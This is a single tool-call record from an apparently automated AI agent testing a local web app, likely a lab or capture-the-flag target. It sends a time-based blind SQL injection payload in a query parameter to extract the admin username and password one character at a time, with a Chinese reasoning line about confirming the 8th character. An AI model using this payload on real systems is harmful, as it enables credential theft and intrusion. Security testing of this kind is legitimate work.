# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 确认第8字符为c(99)以完成admin:jc前缀提取

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则第8字符确认为c(99), 否则需重新评估范围","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),8,1))=99,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"确认第8字符为c(99)以完成admin:jc前缀提取","identifier":"sqli_time_blind_char8_confirm","next_movements":[]}
```

